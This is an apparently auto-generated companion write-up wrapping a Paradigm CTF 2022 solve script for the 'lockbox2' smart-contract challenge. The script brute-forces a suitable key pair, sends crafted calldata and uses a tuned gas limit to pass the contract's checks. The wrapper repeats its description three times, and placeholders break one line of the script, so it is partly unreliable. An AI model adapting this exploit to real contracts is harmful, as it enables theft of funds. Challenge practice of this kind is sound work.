# private

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5F254B2E4C9EA30A`
> Repository: paradigmxyz/paradigm-ctf-2022
> Original path: lockbox2/private/solve.py
> Source: https://github.com/paradigmxyz/paradigm-ctf-2022/blob/04a221063cc4c6a43daae6cd305c25f8acc727cb/lockbox2/private/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Paradigm CTF 2022
**Difficulty:** 

## Description

Need to find some a private key corresponding to a public key that is also valid bytecode. An easy way to do this is to find one with a public key that has a zero byte at the start (since this is the STOP instruction). # get address of lockbox2 contract

## Concept

Need to find some a private key corresponding to a public key that is also valid bytecode. An easy way to do this is to find one with a public key that has a zero byte at the start (since this is the STOP instruction). # get address of lockbox2 contract

## Objective

Use the documented private script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- private
- miscellaneous

## Phases

### analysis: Review the documented script

Need to find some a private key corresponding to a public key that is also valid bytecode. An easy way to do this is to find one with a public key that has a zero byte at the start (since this is the STOP instruction). # get address of lockbox2 contract

**Expected:** The script's inputs and assumptions match the target.

### exploitation: private

Run the documented private script with challenge-specific values.

```python
from paradigmctf.eth_challenge import *

from web3 import Web3
from eth_keys import keys
from eth_account import Account
from eth_account.signers.local import LocalAccount
from random import randint

# Need to find some a private key corresponding to a public key that is also valid bytecode. An easy way to do this is to find one with 
# a public key that has a zero byte at the start (since this is the STOP instruction). 
def find_account() -> LocalAccount:
    while True:
        i = randint(0, 2**256-1)
        priv = i.to_bytes(32, byteorder="little")
        pub = keys.PrivateKey(priv).public_key
        if pub.to_bytes()[0] == 0:
            return Account.from_key(priv), pub.to_hex()[2:]

account, account_pubkey = find_account()

def solve(web3: Web3, player: Account, setup: str):
    
    send_tx(web3, {
        "from": player.address,
        "to": account.address,
        "value": web3.toWei(100, "ether"),
    })

    # get address of lockbox2 contract
    lockbox2Addr = web3.eth.call(
            {
                "from": account.address,
                "to": setup,
                "data": web3.sha3(text="lockbox2()")[:4].hex(),
            }
        )[-20:]

    data =  "0x890d6908"                                                                # solve() function selector
    data += "0000000000000000000000000000000000000000000000000000000000000061"          # 97 (prime number)
    data += "00000000000000000000000000000000000000000000000000000000000001af"          # 431 (prime number)
    data += "0000000000000000000000000000000000000000000000000000000000000001"          # 1
    data += "000000000000000000000000000000000000000000000000000000000000000100"        # 1 (followed by two zeroes so that bytes in stage 4 isn't too long)
    data += f"<REDACTED_FLAG><REDACTED_FLAG>60205260406000f3"     # initcode to create contract with pub_key as bytecode
    data += "0" * (998 - len(data))                                                     # fill up the rest of the remaining space with 0

    sign_send_tx(web3, account, {
        "to": lockbox2Addr,
        "gas": 430000,              # Carefully chosen gas amount, enough for inner call to OOG but outer call still has enough
        "gasPrice": 0,
        "nonce": 0,
        "data": data
    })

run_solver(solve)
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `paradigmxyz/paradigm-ctf-2022`
- Path: `lockbox2/private/solve.py`
- Commit: `04a221063cc4c6a43daae6cd305c25f8acc727cb`
- URL: https://github.com/paradigmxyz/paradigm-ctf-2022/blob/04a221063cc4c6a43daae6cd305c25f8acc727cb/lockbox2/private/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
